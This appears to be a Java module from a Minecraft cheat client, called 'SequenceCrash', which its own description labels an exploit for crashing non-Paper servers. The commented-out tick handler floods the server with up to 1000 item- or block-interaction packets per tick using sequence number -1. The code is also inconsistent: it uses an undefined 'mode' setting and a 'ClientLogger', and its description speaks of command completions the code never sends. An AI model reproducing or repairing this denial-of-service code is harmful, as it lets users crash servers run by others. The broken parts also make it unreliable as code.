package cafe.omada.client.module.modules.Crash;

import net.minecraft.network.packet.c2s.play.PlayerInteractBlockC2SPacket;
import net.minecraft.network.packet.c2s.play.PlayerInteractItemC2SPacket;
import net.minecraft.util.Hand;
import net.minecraft.util.hit.BlockHitResult;
import net.minecraft.util.math.BlockPos;
import net.minecraft.util.math.Direction;
import net.minecraft.util.math.Vec3d;

import org.lwjgl.glfw.GLFW;

import cafe.omada.client.event.events.TickEvent;
import cafe.omada.client.eventbus.ClientSubscribe;
import cafe.omada.client.module.Module.Category;
import cafe.omada.client.module.Module;
import cafe.omada.client.setting.settings.BooleanSetting;
import cafe.omada.client.setting.settings.ModeSetting;
import cafe.omada.client.setting.settings.NumberSetting;

public class SequenceCrash extends Module {
	public final NumberSetting amount = new NumberSetting("amount", "How many packets to send to the server per tick", 1, 100, 1000, 1);
	public final BooleanSetting autodisable = new BooleanSetting("auto disable", "automatically disable on kick", true);

		public SequenceCrash() {
			super("SequenceCrash", "Exploit for crashing servers using command completions. only works on non-paper", GLFW.GLFW_KEY_UNKNOWN, Category.CRASH);
			this.addSettings(amount, autodisable);
		}
		/*
		 * dont be like me
		 * 
        @ClientSubscribe
        private void onTick(TickEvent.Post event) {
            switch (mode.get()) {
                case Item -> {
                    for (int i = 0; i < amount.get(); i++) {
                        ClientLogger.getNetworkHandler().sendPacket(new PlayerInteractItemC2SPacket(Hand.MAIN_HAND, -1));
                    }
                }
                case Block -> {
                    Vec3d pos = new Vec3d(mc.player.getX(), mc.player.getY(), mc.player.getZ());
                    BlockHitResult bhr = new BlockHitResult(pos, Direction.DOWN, BlockPos.ofFloored(pos), false);
                    for (int i = 0; i < amount.get(); i++) {
                        mc.getNetworkHandler().sendPacket(new PlayerInteractBlockC2SPacket(Hand.MAIN_HAND, bhr, -1));
                    }
                }
            }
        } */
    }

